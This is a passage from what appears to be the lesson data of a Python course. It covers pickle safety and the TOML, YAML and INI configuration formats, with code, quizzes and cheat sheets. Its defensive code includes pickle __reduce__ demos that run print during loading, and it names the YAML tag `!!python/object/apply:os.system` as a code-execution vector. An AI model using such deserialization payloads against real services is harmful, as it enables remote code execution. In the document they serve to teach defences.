      c: ["key","Check a signature before loading, or allow only a few names in `find_class`. Never a list of forbidden ones."], on: ["evil"], o: {"mem":{"l":"If you cannot avoid it","c":["bytes + HMAC","compare_digest: right?","only then loads"],"hl":[2]}},
      f: [["evil","mem","good","compare_digest: right?"]], note: "if (module, name) in ALLOWED: return super().find_class(module, name)", m: ["bytes + HMAC","compare_digest: right?","only then loads"] },
    { tag: "THEORY", n: "Protocols", h: "Which version do you write?", 
      p: ["There are protocols 0 to 5. The higher, the more compact and quicker. `pickle.DEFAULT_PROTOCOL` is what `dump` takes without being asked: 4 from Python 3.8 on, 5 from 3.14 on. `loads` recognises the protocol by itself. If an older Python has to read the file, write with a protocol it knows. Between the versions that are supported today this is no longer a problem, as all of them know 5.",
          "Compared with JSON a pickle is often about the same size, and quick for many small Python objects, since it is made for them. But speed is not a reason to accept the danger. For numbers in large arrays there are better ways: `numpy.save` with `allow_pickle=False`, Arrow, Parquet. And a pickle cannot be read by any other language, can hardly be examined by people, and cannot be searched in a database."],
      c: ["key","Protocol 5 is known to all supported versions. `loads` recognises it by itself."], on: ["bytes"], o: {"mem":{"l":"Protocols","c":["DEFAULT_PROTOCOL","3.8 to 3.13: 4","from 3.14: 5"],"hl":[2]}},
      f: [["bytes","mem","good","3.8 to 3.13: 4"]], note: "pickle.dumps(x, protocol=pickle.HIGHEST_PROTOCOL)", m: ["DEFAULT_PROTOCOL","3.8 to 3.13: 4","from 3.14: 5"] },
    { tag: "CASE", n: "The alternatives", h: "What do you take instead?", 
      p: ["For data between services and for files that should live: JSON with a model that knows the types. For tables: Parquet. For compact and quick messages: MessagePack or Protobuf. For many small things with keys on one computer: SQLite, instead of `shelve`, which uses pickle inside. For settings: TOML. All of them describe data and not a program, and at worst produce wrong data, but no foreign code.",
          "For models of machine learning: `safetensors` for weights, ONNX for whole models. scikit-learn still often uses joblib, so pickle; there load only files that you made yourself, and note the version of the library with them. There is also `marshal`, with which Python writes its `.pyc` files. It is not safe either, and its format changes between versions, so it is nothing for your data. If a library offers you a “safe mode”, read what exactly it permits."],
      c: ["key","Data formats describe data. The worst they give you is wrong data."], on: ["load"], o: {"mem":{"l":"The alternatives","c":["who writes, how long does it live?","own process, minutes: pickle","everything else: a data format"],"hl":[2]}},
      f: [["load","mem","good","own process, minutes: pickle"]], note: "json · msgpack · protobuf · parquet · sqlite · safetensors", m: ["who writes, how long does it live?","own process, minutes: pickle","everything else: a data format"],
      table: [["Purpose","Instead of pickle"],["API, file, queue","JSON + model"],["table","Parquet"],["key and value, local","SQLite"],["weights of a model","safetensors"]] },
    { tag: "INTERVIEW", n: "Asked in interviews", h: "“Why is pickle dangerous?”", 
      p: ["“Because a pickle is a program for a small stack machine. It can fetch any importable function by name and call it, for example through `__reduce__`. So whoever controls the bytes runs code during `loads`. Checking afterwards is too late. I use it only between my own processes, as in multiprocessing.” With this you have said more than most. Then add an example from life: a session cookie with a pickle in it, or a cache in Redis that others can write to.",
          "Follow-ups: “How would you repair an application that stores pickles in cookies?” Change to signed JSON, and let the old cookies expire. “What does a pickle contain?” Name of the class and state, no code, and `__init__` does not run. “How do you pickle an object with a lock?” `__getstate__` and `__setstate__`. “Is a signature enough?” It proves the origin, as long as the key is secret. “Why does a lambda not work?” It has no name by which it could be found."],
      c: ["key","Fetch by name, call, during loading: three words that explain the danger."], on: ["evil"], o: {"mem":{"l":"Asked in interviews","c":["cookie with a pickle","attacker writes their own","code on the server"],"hl":[2]}},
      f: [["evil","mem","good","attacker writes their own"]], note: "data = json.loads(signer.unsign(cookie))", m: ["cookie with a pickle","attacker writes their own","code on the server"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Pickle stores the name of the class and the state, and builds the object without `__init__`. Functions and classes go by name, so no lambdas. `__getstate__` leaves things out, `__setstate__` creates them anew and converts old versions, `__reduce__` decides about the building, and `copyreg` does so for foreign classes. After a rename of modules or fields old pickles no longer fit.",
          "Loading means running. So never load foreign bytes, whether from cookies, uploads, queues, open caches or model files from the internet. If you cannot avoid it, check a signature before loading or allow only a few names. For everything that lives long, or goes to others, choose a data format. Between your own processes pickle is good, and there it works for you all day without your noticing. Look at suspicious files only with `pickletools`."],
      c: ["key","Between your own processes: yes. From outside, or for long storage: no."], on: ["obj"], o: {"mem":{"l":"The rules","c":["bytes","who could have written them?","only I: pickle, otherwise JSON"],"hl":[2]}},
      f: [["obj","mem","good","who could have written them?"]], note: "grep for pickle.loads, joblib.load, read_pickle, torch.load, yaml.load", m: ["bytes","who could have written them?","only I: pickle, otherwise JSON"],
      table: [["Method","Purpose"],["__getstate__","what is stored"],["__setstate__","fill, convert old ones"],["__reduce__","which call rebuilds it"],["find_class","which names are allowed"]] },
  ],
  code: { title: 'PYTHON', name: "what_is_stored.py", local: "the browser cannot pickle classes of a program", src: `import pickle
import pickletools
import threading

class Order:
    def __init__(self, id):
        print("  __init__ runs")
        self.id, self.state = id, "new"

order = Order(7)
data = pickle.dumps(order)
print("contains the name:", b"Order" in data, "| the state:", b"state" in data, "| the code:", b"__init__ runs" in data)
back = pickle.loads(data)
print("loaded without __init__:", vars(back), back is not order)

shared = [1]
a, b = pickle.loads(pickle.dumps((shared, shared)))
print("the same list twice stays one:", a is b)
circle = []
circle.append(circle)
print("a circle:", (c := pickle.loads(pickle.dumps(circle)))[0] is c)
for name, x in {"lambda": lambda: 1, "lock": threading.Lock(), "generator": (i for i in ())}.items():
    try:
        pickle.dumps(x)
    except (pickle.PicklingError, TypeError) as e:
        print(f"{name}: {type(e).__name__}")

class Harmless:                                          # no word of it says what loading will do
    def __reduce__(self):
        return (print, ("  this ran during loads!",))
data = pickle.dumps(Harmless())
print("names in the stream:", [arg for op, arg, _ in pickletools.genops(data) if isinstance(arg, str)])
result = pickle.loads(data)
print("and the result is:", result)`, out: `  __init__ runs
contains the name: True | the state: True | the code: False
loaded without __init__: {'id': 7, 'state': 'new'} True
the same list twice stays one: True
a circle: True
lambda: PicklingError
lock: TypeError
generator: TypeError
names in the stream: ['builtins', 'print', '  this ran during loads!']
  this ran during loads!
and the result is: None
` },
  codes: [{ title: 'PYTHON', name: "under_control.py", local: "the browser cannot pickle classes of a program", src: `import copyreg
import hashlib
import hmac
import io
import pickle
import threading
from datetime import date
from decimal import Decimal

class Counter:
    version = 2
    def __init__(self):
        self.count, self.unit, self.lock = 0, "pieces", threading.Lock()

    def __getstate__(self):
        state = self.__dict__.copy()                     # a copy: the living object keeps its lock
        del state["lock"]
        return state | {"version": self.version}

    def __setstate__(self, state):
        if state.pop("version", 1) < 2:                  # version 1 called the field "n"
            state = {"count": state["n"], "unit": "pieces"}
        self.__dict__.update(state, lock=threading.Lock())

c = Counter()
c.count = 5
d = pickle.loads(pickle.dumps(c))
print("count:", d.count, "| a lock of its own:", d.lock is not c.lock, "| original intact:", hasattr(c, "lock"))
old = Counter.__new__(Counter)
old.__setstate__({"n": 3})
print("state of version 1:", old.count, old.unit)

class Money:
    def __init__(self, amount, currency):
        if amount < 0:
            raise ValueError("negative")
        self.amount, self.currency = amount, currency
copyreg.pickle(Money, lambda m: (Money, (m.amount, m.currency)))      # like __reduce__, from outside
m = pickle.loads(pickle.dumps(Money(5, "EUR")))
print("through the constructor:", m.amount, m.currency)

ALLOWED = {("datetime", "date"), ("decimal", "Decimal")}
class Careful(pickle.Unpickler):
    def find_class(self, module, name):
        if (module, name) not in ALLOWED:
            raise pickle.UnpicklingError(f"{module}.{name} is not allowed")
        return super().find_class(module, name)

class Attack:
    def __reduce__(self):
        return (print, ("never seen",))
for x in ({"due": date(2026, 5, 1), "sum": Decimal("1.10")}, Attack()):
    try:
        print("careful:", Careful(io.BytesIO(pickle.dumps(x))).load())
    except pickle.UnpicklingError as e:
        print("refused:", e)

KEY = b"from the settings, not from the code"
def seal(x):
    data = pickle.dumps(x)
    return hmac.digest(KEY, data, hashlib.sha256) + data
def unseal(blob):
    mark, data = blob[:32], blob[32:]
    if not hmac.compare_digest(mark, hmac.digest(KEY, data, hashlib.sha256)):
        raise ValueError("wrong signature: not loaded")
    return pickle.loads(data)                            # only now
print("sealed:", unseal(seal([1, 2])))
try:
    unseal(bytes(32) + pickle.dumps(Attack()))
except ValueError as e:
    print(e)`, out: `count: 5 | a lock of its own: True | original intact: True
state of version 1: 3 pieces
through the constructor: 5 EUR
careful: {'due': datetime.date(2026, 5, 1), 'sum': Decimal('1.10')}
refused: builtins.print is not allowed
sealed: [1, 2]
wrong signature: not loaded
` }],
  quiz: [["What is stored in the pickle of an object of your class?",["Class with code, and state","The name of the class and the state","Only the text from `repr`"],1,"The class is imported by its name when loading, so it must exist there."],["You check the type of the object directly after `pickle.loads`. Does this protect you?",["Yes","Only with protocol 5","No, foreign code has already run by then"],2,"The functions named in the stream are called during loading."],["Your object has a lock and must go to another process. What do you write?",["`__getstate__` without the lock and `__setstate__` with a new one","A `lambda`","`__init__` with `pickle=True`"],0,"A lock cannot be pickled. The new object needs one of its own."]],
  cheat: ["`pickle.dumps(x)`, `pickle.loads(b)`: name of the class + state. `__init__` is not called.","**Never** load foreign bytes: `loads` calls every function named in them.","The same danger: `shelve`, `joblib.load`, `pandas.read_pickle`, `torch.load(weights_only=False)`.","`__getstate__`: `s = self.__dict__.copy(); del s[\"lock\"]; return s`. `__setstate__`: fill and create anew.","`__reduce__` → `(callable, args)`. Foreign class: `copyreg.pickle(cls, function)`.","Not possible: lambda, inner classes, files, sockets, locks, generators.","Looking without running: `python -m pickletools file.pkl`.","Instead: JSON + model, MessagePack, Protobuf, Parquet, SQLite, safetensors."],
}),
/* == end pickle-copyreg == */
/* == toml-yaml-ini == */
'toml-yaml-ini': lesson({
  min: 26,
  learn: ["Read TOML with `tomllib` and know its types","Load YAML safely, and say what `yaml.load` can do","Explain the Norway problem and how to avoid it","Use `configparser` with sections, defaults and types","Merge defaults, file and environment, and check the result","Choose a format for the settings of a project"],
  met: ["Input", "Operation", "Result"],
  boxes: [["file","Settings file","doc","TOML, YAML or INI"],["parser","Parser","gear","text to values"],["model","Checked settings","shield","types and limits"],["app","Your program","server","starts, or refuses"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Settings for people", h: "Why not simply JSON?", 
      p: ["Your shop service needs a port, a database address, a list of countries and a time limit. These values differ between your laptop and the server, so they do not belong in the code. They go into a file that people write by hand, read in a review, and change at two in the morning when something is broken. That last sentence decides the format: it must allow comments, forgive little, and show clearly what a value is.",
          "JSON is made for programs. It has no comments, a comma too many breaks it, and a long text needs `\\n`. So three other formats are common in Python projects. TOML is the one in `pyproject.toml`. YAML runs Docker Compose, Kubernetes and GitHub Actions. INI is the oldest and lives on in `tox.ini`, `setup.cfg` and `alembic.ini`. This lesson shows what each one turns your text into, because the surprises are all there."],
      c: ["key","A settings file is written by people. Comments and clear types matter more than speed."], on: ["file"], o: {"mem":{"l":"Settings for people","c":["port, countries, time limit","written by hand","read at the start"],"hl":[2]}},
      f: [["file","mem","good","written by hand"]], note: "# raised after the outage in May", m: ["port, countries, time limit","written by hand","read at the start"] },
    { tag: "CONCEPT", n: "TOML in five minutes", h: "What does the file become?", v: "Python 3.11", 
      p: ["A TOML file is a dictionary. `port = 8000` is a key with a value, and `[database]` starts a table, which means a dictionary inside. `[database.pool]` goes one level deeper. A list of tables has double brackets: each `[[server]]` adds one more dictionary to the list `server`. The order of the tables does not matter, and indentation means nothing. You may define a table only once, and a key only once; a second time is an error and not a silent overwriting.",
          "Since Python 3.11 `tomllib` is in the standard library. `tomllib.load(f)` wants a file opened with `\"rb\"`, since TOML is always UTF-8 and the parser wants to decode it itself. `tomllib.loads(text)` takes a string. A mistake raises `tomllib.TOMLDecodeError`, a `ValueError`, with line and column. For older versions there is the package `tomli` with the same functions. And `tomllib` only reads: there is no `dump`."],
      c: ["key","`[table]` is a dictionary, `[[table]]` adds to a list. Open the file with `\"rb\"`."], on: ["parser"], o: {"mem":{"l":"TOML in five minutes","c":["[[server]] written twice","tomllib.load","{\"server\": [{…}, {…}]}"],"hl":[2]}},
      f: [["parser","mem","good","tomllib.load"]], note: "with open(\"shop.toml\", \"rb\") as f: settings = tomllib.load(f)", m: ["[[server]] written twice","tomllib.load","{\"server\": [{…}, {…}]}"] },
    { tag: "CONCEPT", n: "Types you can see", h: "How does TOML know what a value is?", 
      p: ["In TOML you can see the type. Text always has quotes, so `\"no\"` is a text and `no` without quotes is an error. Truth values are `true` and `false`, in lower case, nothing else. `1.20` is a float, `\"1.20\"` is a text. Dates have a type of their own: `2026-05-01` becomes a `date`, and with time and zone a `datetime`. Numbers may contain underscores, `1_000_000`, and `0xff` works too. There is no null: a missing value is simply left out.",
          "Two traps remain. In double quotes the backslash is a sign: `\"C:\\new\"` contains a line break. Single quotes take everything literally, `'C:\\new'`, which is what you want for Windows paths and regular expressions. And the order in the file matters in one way: a key after `[database]` belongs to `database`, even if you meant it for the top. So the simple keys stand first, and the tables come after them. Python 3.15 also reads TOML 1.1, with inline tables over several lines; 3.14 refuses them."],
      c: ["warn","A key written below `[database]` belongs to `database`. Top-level keys come first."], on: ["parser"], o: {"mem":{"l":"Types you can see","c":["'C:\\new' and \"C:\\new\"","single, double quotes","a path, a line break"],"hl":[2]}},
      f: [["parser","mem","good","single, double quotes"]], note: "debug = false      # not no, off or False", m: ["'C:\\new' and \"C:\\new\"","single, double quotes","a path, a line break"] },
    { tag: "CASE", n: "Writing it back", h: "How do you change a TOML file?", 
      p: ["Suppose a tool should raise the version in `pyproject.toml`. Reading is easy, but the standard library cannot write. The package `tomli-w` turns a dictionary into TOML, and this is fine for a file that only your program writes. For a file that people maintain it is wrong: comments, blank lines and the order they chose are gone, since the dictionary never contained them. The next review shows two hundred changed lines instead of one.",
          "`tomlkit` solves this. It keeps the whole document with comments and spaces, behaves like a dictionary, and writes back exactly what you did not touch. So: `doc = tomlkit.parse(text)`, change `doc[\"project\"][\"version\"]`, then `tomlkit.dumps(doc)`. For YAML the package `ruamel.yaml` does the same job. The general rule: a parser gives you values, and a file is more than its values. If a person looks after the file, use a library that keeps the document."],
      c: ["key","`tomllib` reads. `tomli-w` writes values. `tomlkit` changes a file and keeps the comments."], on: ["file"], o: {"mem":{"l":"Writing it back","c":["one version changed","tomlkit","one line in the diff"],"hl":[2]}},
      f: [["file","mem","good","tomlkit"]], note: "doc[\"project\"][\"version\"] = \"1.4.1\"", m: ["one version changed","tomlkit","one line in the diff"] },
    { tag: "CONCEPT", n: "How YAML is built", h: "What do the blanks mean?", 
      p: ["YAML shows structure through indentation, like Python. `key: value` is an entry of a dictionary, `- value` one of a list, and what stands further in belongs to the line above. The blank after the colon is required: `a:b` is a text, and `a: b` a dictionary. Tabs are forbidden for indenting. Every JSON-style list or dictionary may also stand on one line, `[1, 2]`, `{a: 1}`. For long texts there are two signs: after `|` line breaks are kept, after `>` they become blanks.",
          "And there are references. `&base` gives a node a name, `*base` uses it again, and `<<: *base` merges its entries into another dictionary. Compose files use this to share settings between services. In Python both places then hold the same object, not a copy, so changing one changes the other. One file can contain several documents, separated by `---`; Kubernetes files do this, and there you need `yaml.safe_load_all`, since `safe_load` refuses a second document."],
      c: ["key","Indentation is structure, the blank after `:` is required, tabs are forbidden."], on: ["parser"], o: {"mem":{"l":"How YAML is built","c":["a: b and a:b","safe_load","{\"a\": \"b\"} and \"a:b\""],"hl":[2]}},
      f: [["parser","mem","good","safe_load"]], note: "command: >   # the following lines become one", m: ["a: b and a:b","safe_load","{\"a\": \"b\"} and \"a:b\""] },
    { tag: "PROBLEM", n: "The Norway problem", h: "Why is a country missing?", 
      p: ["The shop delivers to Germany, Sweden and Norway: `countries: [de, se, no]`. After loading, the list is `['de', 'se', False]`. Text needs no quotes in YAML, so the parser guesses from the look, and in YAML 1.1 `no` means false. So do `yes`, `on` and `off`, in lower case, upper case or with a capital. YAML 1.2 dropped this in 2009, but PyYAML still follows 1.1. The key `on:` in a GitHub workflow even becomes `True`.",
          "It goes on with numbers. The version `3.10` becomes the float 3.1, and your tests run on the wrong Python. `010` becomes 8, since a leading zero means octal. `22:22`, a port mapping, becomes 1342, because YAML 1.1 knows numbers to the base 60. A Git hash of only digits becomes an integer. And the reverse: `1e3` stays a text, as PyYAML wants a point and a sign. None of this raises an error. The remedy is dull and works: put quotes around every text."],
      c: ["warn","`no`, `on`, `3.10`, `010` and `22:22` are not texts in YAML. Quote every text."], bad: ["parser"], o: {"mem":{"l":"The Norway problem","c":["[de, se, no]","safe_load","['de', 'se', False]"],"hl":[2]}},
      f: [["parser","mem","bad","safe_load"]], note: "python: \"3.10\"", m: ["[de, se, no]","safe_load","['de', 'se', False]"] },
    { tag: "PROBLEM", n: "yaml.load runs code", h: "What can a settings file do to you?", 
      p: ["YAML has tags that name a type. PyYAML went further and added tags for Python: `!!python/object/apply:os.system [\"…\"]` calls a function while loading. It is the same trouble as with pickle. For years `yaml.load(text)` did exactly this, and many applications were open to anybody who could send them a YAML file. Since PyYAML 6 the function requires a loader, so a careless call is now a TypeError instead of an open door.",
          "So use `yaml.safe_load`. It knows only simple types: text, numbers, truth values, dates, lists, dictionaries, and refuses every other tag with a `ConstructorError`. `UnsafeLoader` runs everything, and `Loader` is the same under an older name. `FullLoader` was meant as something in between; holes were found in it more than once, so do not give it foreign files. Searching the project for `yaml.load(` belongs in every review, and linters such as Ruff report it by themselves (rule S506)."],
      c: ["warn","`yaml.safe_load`, always. `yaml.load` with `Loader` or `UnsafeLoader` runs foreign code."], bad: ["parser"], o: {"mem":{"l":"yaml.load runs code","c":["!!python/object/apply:os.system","safe_load","ConstructorError"],"hl":[2]}},
      f: [["parser","mem","bad","safe_load"]], note: "settings = yaml.safe_load(f)", m: ["!!python/object/apply:os.system","safe_load","ConstructorError"] },
    { tag: "PROBLEM", n: "A small file, a huge tree", h: "Is safe_load safe for everything?", 
      p: ["`safe_load` protects from foreign code, not from every attack. With references a file of 350 bytes can describe a list with nine entries, each of which points to a list with nine, seven levels deep. Loading is quick, because Python only stores references. But as soon as you print it, turn it into JSON or walk through it, there are millions of entries, and the memory is gone. This is called a YAML bomb, or “billion laughs”, after the same trick in XML.",
          "For your own settings files this does not matter. For files that strangers upload it does: limit the size, forbid references if you do not need them, and check the result against a model before anything walks through it. There is another silent fault: a key that appears twice is an error in TOML, but in PyYAML the last one wins. In a file of 600 lines somebody adds `timeout` a second time at the bottom, and nobody sees why the upper one has no effect. The tool `yamllint` finds that."],
      c: ["key","`safe_load` stops foreign code. Size, references and double keys are still your job."], bad: ["parser"], o: {"mem":{"l":"A small file, a huge tree","c":["timeout: 5 … timeout: 60","safe_load, no error","{\"timeout\": 60}"],"hl":[2]}},
      f: [["parser","mem","bad","safe_load, no error"]], note: "if len(text) > 100_000: raise ValueError(\"too large\")", m: ["timeout: 5 … timeout: 60","safe_load, no error","{\"timeout\": 60}"] },
    { tag: "CONCEPT", n: "INI and configparser", h: "What does the old format still do?", 
      p: ["An INI file has sections in square brackets and lines with `key = value`. `configparser.ConfigParser()` reads it, and `cfg[\"db\"][\"port\"]` gives the value. Everything is text, there is no list and no nesting. For types there are `getint`, `getfloat` and `getboolean`; the last one understands `yes`, `on`, `1` and their opposites. Never write `bool(cfg[\"db\"][\"debug\"])`, since `\"off\"` is a text that is not empty, and therefore true.",
          "Some habits are surprising. Keys are turned to lower case. The section `[DEFAULT]` supplies values for all others. `%(host)s` inserts another value, so a password with a `%` raises an `InterpolationSyntaxError` when you read it; write `%%`, or create the parser with `interpolation=None`. A note behind a value, `x = 5 ; note`, belongs to the value unless you set `inline_comment_prefixes`. And `cfg.read(\"missing.ini\")` raises nothing: it returns the list of files it could read, so check that list."],
      c: ["warn","`cfg.read(path)` is silent if the file is missing. Compare the returned list."], on: ["parser"], o: {"mem":{"l":"INI and configparser","c":["debug = off","bool(…) and getboolean(…)","True and False"],"hl":[2]}},
      f: [["parser","mem","good","bool(…) and getboolean(…)"]], note: "cfg = configparser.ConfigParser(interpolation=None)", m: ["debug = off","bool(…) and getboolean(…)","True and False"] },
    { tag: "SOLUTION", n: "Defaults, file, environment", h: "Which value wins?", 
      p: ["Most services take their settings from several places. A common order, from weak to strong: defaults in the code, then the file, then environment variables, then the command line. So the same image runs everywhere, and only what differs is set outside. When you merge, do it level by level. `defaults | from_file` replaces the whole table `database`, and a port that stood only in the defaults is lost. A short recursive function merges tables and replaces everything else.",
          "Environment variables are always text. Agree on names such as `SHOP_DATABASE__PORT`, with two underscores for a level, and convert according to the type of the default. Passwords and keys belong neither in the file nor in Git; they come from the environment or from a secret store. A file `.env` for the laptop stands in `.gitignore`. And let the program be able to say where a value came from, without printing secrets: at night this is the first question."],
      c: ["key","Defaults < file < environment < command line, merged level by level. Secrets never in the file."], on: ["model"], o: {"mem":{"l":"Defaults, file, environment","c":["file: port 5432","SHOP_DATABASE__PORT=6000","6000, as an int"],"hl":[2]}},
      f: [["model","mem","good","SHOP_DATABASE__PORT=6000"]], note: "settings = merge(merge(DEFAULTS, from_file), from_env)", m: ["file: port 5432","SHOP_DATABASE__PORT=6000","6000, as an int"] },
    { tag: "SOLUTION", n: "Check at the start", h: "When do you want to hear of a typing error?", 
      p: ["A parser checks only the grammar. `timout = 5` is perfect TOML, and your program goes on with the default for `timeout`, until somebody wonders weeks later. So the dictionary goes through a check before anything else happens: unknown keys are an error, required ones must be there, types and limits must fit. Collect all faults and show them together with their path, `database.port: 70000 is not between 1 and 65535`. Then the program stops, before it has taken a request.",
          "With a dataclass and thirty lines this is done by hand, as in the program of this lesson. Pydantic does it for you: a model with `extra=\"forbid\"`, and `pydantic-settings` also reads environment, `.env` and TOML in a chosen order. After that, pass on the object and not the dictionary: `settings.database.port` is checked by the editor, `cfg[\"databse\"]` is not. Make it immutable with `frozen=True`, so that nobody changes a setting in the middle of a request."],
      c: ["key","Unknown keys are errors. Check once at the start, then pass on a typed, frozen object."], on: ["model"], o: {"mem":{"l":"Check at the start","c":["timout = 5","unknown key","the program does not start"],"hl":[2]}},
      f: [["model","mem","good","unknown key"]], note: "@dataclass(frozen=True, slots=True)", m: ["timout = 5","unknown key","the program does not start"] },
    { tag: "THEORY", n: "Which format?", h: "How do you decide?", 
      p: ["TOML for the settings of a Python program: types are visible, the parser comes with Python, and `pyproject.toml` has made it familiar. Its weak point is depth; four levels of nested tables are hard to read. YAML where the tool demands it, in Kubernetes, Compose, Ansible and workflows, and for deep structures with much text. Its weak point is guessing. INI only where it already exists. JSON if programs write the file and people hardly look at it.",
          "In existing projects the format is given, and then the rules around it count: a schema that the editor knows, a linter in the pipeline, quotes around texts. Two things you should avoid. A Python file as settings, `from settings import *`, is handy, but it can do anything and cannot be read by other tools; Django lives with it, so keep it plain. And logic in YAML, with loops and conditions through templates, is a programming language without a debugger. From there on real code is better."],
      c: ["key","Your own program: TOML. The tool demands it: YAML with quotes. INI only if it is there already."], on: ["file"], o: {"mem":{"l":"Which format?","c":["who writes it, how deep?","people, two levels","TOML"],"hl":[2]}},
      f: [["file","mem","good","people, two levels"]], note: "[tool.shop]   # in pyproject.toml, for tools", m: ["who writes it, how deep?","people, two levels","TOML"],
      table: [["Format","Types","Weak point"],["TOML","visible","deep nesting"],["YAML","guessed","no, on, 3.10"],["INI","all text","no lists"],["JSON","visible","no comments"]] },
    { tag: "INTERVIEW", n: "Asked in interviews", h: "“How do you handle settings in a service?”", 
      p: ["“Defaults in the code, a TOML file for what differs, environment variables on top, secrets only from the environment or a secret store. All of it is merged once at the start and checked against a model that refuses unknown keys. If something is wrong the process ends with a list of the faults, so a bad deployment never receives traffic. The rest of the code gets a frozen object as an argument and does not read the environment itself. So tests simply create another object.”",
          "Follow-ups you should expect: “What is the Norway problem?” `no` becomes False in YAML 1.1; quotes. “Why is `yaml.load` dangerous?” Tags may call Python functions; `safe_load`. “Change settings without a restart?” Possible, but then load, check and exchange the whole object at once, and keep the old one if the new one is wrong. “Where does the database password go?” Not into Git, not into the image, not into the log."],
      c: ["key","Merge once, check once, refuse early, pass on a frozen object."], on: ["app"], o: {"mem":{"l":"Asked in interviews","c":["wrong port in the file","check at the start","the old version keeps running"],"hl":[2]}},
      f: [["app","mem","good","check at the start"]], note: "def create_app(settings: Settings) -> App: ...", m: ["wrong port in the file","check at the start","the old version keeps running"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Settings are written by people, so choose a format with comments and visible types. For your own programs this is TOML: `tomllib.load` with a file opened as `\"rb\"`, simple keys first, single quotes for paths, `tomlkit` if you change a file that people maintain. In YAML put quotes around every text, since `no`, `on`, `3.10`, `010` and `22:22` become something else, and load only with `safe_load`.",
          "In INI everything is text: `getint`, `getboolean`, and check what `read` returns. Merge defaults, file and environment level by level. Then check the result once, with unknown keys as errors, and stop the program if something is wrong. Pass on a frozen object with types. Secrets come from outside and never appear in the file, in Git or in the log. And have a test load every settings file of the project, so that a mistake is found in the pipeline."],
      c: ["key","TOML first, YAML with quotes and `safe_load`, INI is text. Merge, check, freeze."], on: ["file"], o: {"mem":{"l":"The rules","c":["text file","parse, merge, check","one frozen object"],"hl":[2]}},
      f: [["file","mem","good","parse, merge, check"]], note: "settings = check(merge(DEFAULTS, tomllib.load(f)))", m: ["text file","parse, merge, check","one frozen object"],
      table: [["Trouble","Remedy"],["no → False","quotes"],["yaml.load","safe_load"],["timout = 5","unknown keys are errors"],["bool(\"off\")","getboolean"]] },
  ],
  code: { title: 'PYTHON', name: "toml_and_ini.py", src: `import configparser
import tomllib

TEXT = r"""
name = "shop"                       # comments are allowed
debug = false
countries = ["de", "se", "no"]      # Norway stays a text
start = 2026-05-01
path = 'C:\\new'                     # single quotes: literally

[database]
port = 5_432

[[server]]
host = "a.example"
[[server]]
host = "b.example"
"""
settings = tomllib.loads(TEXT)
for key, value in settings.items():
    print(f"{key:10} {value!r}")

print("--- mistakes")
for bad in ("debug = no", "port = 1\\nport = 2", 'path = "C:\\\\users"', "a = null", "[db]\\nx = 1\\n[db]\\ny = 2"):
    try:
        tomllib.loads(bad)
    except tomllib.TOMLDecodeError as e:
        print(f"{bad!r:30} {e}")

print("--- INI")
cfg = configparser.ConfigParser()
cfg.read_string("""
[DEFAULT]
host = localhost
[db]
Port = 5432
debug = off
url = pg://%(host)s:%(port)s
password = 50%off
""")
db = cfg["db"]
print(dict(cfg.items("db", raw=True)))
print("text:", repr(db["port"]), "| getint:", db.getint("port"), "| url:", db["url"])
print("bool():", bool(db["debug"]), "| getboolean():", db.getboolean("debug"))
try:
    db["password"]
except configparser.InterpolationSyntaxError as e:
    print("InterpolationSyntaxError:", e)
print("missing file:", cfg.read("no_such_file.ini"))`, out: `name       'shop'
debug      False
countries  ['de', 'se', 'no']
start      datetime.date(2026, 5, 1)
path       'C:\\\\new'
database   {'port': 5432}
server     [{'host': 'a.example'}, {'host': 'b.example'}]
--- mistakes
'debug = no'                   Invalid value (at line 1, column 9)
'port = 1\\nport = 2'           Cannot overwrite a value (at end of document)
'path = "C:\\\\users"'           Invalid hex value (at line 1, column 13)
'a = null'                     Invalid value (at line 1, column 5)
'[db]\\nx = 1\\n[db]\\ny = 2'     Cannot declare ('db',) twice (at line 3, column 4)
--- INI
{'host': 'localhost', 'port': '5432', 'debug': 'off', 'url': 'pg://%(host)s:%(port)s', 'password': '50%off'}
text: '5432' | getint: 5432 | url: pg://localhost:5432
bool(): True | getboolean(): False
InterpolationSyntaxError: '%' must be followed by '%' or '(', found: '%off'
missing file: []
` },
  codes: [{ title: 'PYTHON', name: "settings.py", src: `import tomllib
from dataclasses import dataclass, fields, is_dataclass
from typing import get_type_hints

@dataclass(frozen=True)
class Database:
    host: str = "localhost"
    port: int = 5432

    def __post_init__(self):
        if not 1 <= self.port <= 65535:
            raise ValueError(f"port: {self.port} is not between 1 and 65535")

@dataclass(frozen=True)
class Settings:
    name: str
    timeout: float = 5.0
    debug: bool = False
    database: Database = Database()

def merge(weak, strong):
    out = dict(weak)
    for k, v in strong.items():
        out[k] = merge(out[k], v) if isinstance(v, dict) and isinstance(out.get(k), dict) else v
    return out

def from_env(env, prefix="SHOP_"):
    """SHOP_DATABASE__PORT=6000 → {"database": {"port": "6000"}}"""
    out = {}
    for name, value in env.items():
        if name.startswith(prefix):
            *tables, key = name.removeprefix(prefix).lower().split("__")
            d = out
            for t in tables:
                d = d.setdefault(t, {})
            d[key] = value
    return out

def convert(value, kind):
    if kind is bool and isinstance(value, str) and value.lower() in ("true", "false"):
        return value.lower() == "true"
    if kind in (int, float) and isinstance(value, str) or kind is float and type(value) is int:
        return kind(value)
    if type(value) is not kind:
        raise ValueError(f"{value!r} is not of type {kind.__name__}")
    return value

def build(cls, data, errors, path=""):
    hints, args, before = get_type_hints(cls), {}, len(errors)
    for k in data.keys() - hints.keys():
        errors.append(f"{path}{k}: unknown key")
    for f in fields(cls):
        if f.name not in data:
            continue
        kind, value = hints[f.name], data[f.name]
        try:
            args[f.name] = build(kind, value, errors, f"{path}{f.name}.") if is_dataclass(kind) else convert(value, kind)
        except ValueError as e:
            errors.append(f"{path}{f.name}: {e}")
    if len(errors) > before:
        return None
    try:
        return cls(**args)
    except TypeError:
        errors.append(f"{path or 'settings'}: a required key is missing")
    except ValueError as e:
        errors.append(f"{path}{e}")

def load(text, env):
    errors = []
    settings = build(Settings, merge(tomllib.loads(text), from_env(env)), errors)
    if errors:
        raise SystemExit("refused:\\n  " + "\\n  ".join(sorted(errors)))
    return settings

good = 'name = "shop"\\ntimeout = 3\\n[database]\\nhost = "db.example"\\n'
print("table lost: ", {"database": {"port": 5432}} | {"database": {"host": "x"}})
print("merged:     ", merge({"database": {"port": 5432}}, {"database": {"host": "x"}}))
print(load(good, {}))
